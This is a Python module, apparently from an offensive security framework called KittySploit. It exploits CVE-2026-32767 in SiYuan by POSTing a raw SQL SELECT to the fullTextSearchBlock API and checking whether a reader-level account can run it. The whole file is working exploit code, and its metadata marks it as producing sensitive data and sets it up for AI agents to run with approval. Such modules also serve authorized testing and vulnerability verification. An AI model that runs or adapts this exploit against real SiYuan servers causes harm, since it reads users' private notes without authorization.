#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-32767 — SiYuan fullTextSearchBlock raw SQL."""

import json

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "SiYuan CVE-2026-32767 SQL probe",
        "description": (
            "Runs SELECT on blocks table via fullTextSearchBlock (method 2)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-32767"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-32767"],
        "tags": ["siyuan", "sqli", "cve-2026-32767", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/siyuan_cve_2026_32767_detect"],
            },
        },
    }

    def run(self):
        payload = json.dumps(
            {
                "query": "select * from blocks where type='d' limit 1",
                "method": 2,
            }
        )
        r = self.http_request(
            "POST",
            "/api/search/fullTextSearchBlock",
            headers={"Content-Type": "application/json"},
            data=payload,
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("fullTextSearchBlock failed")
            return False
        body = r.text or ""
        if "requires administrator privileges" in body:
            print_error("SQL blocked")
            return False
        if '"blocks":[{' not in body or '"type":"NodeDocument"' not in body:
            print_error("Unexpected response")
            return False
        print_success("SiYuan executed raw SQL as reader")
        self.set_info(severity="critical", cve="CVE-2026-32767")
        return True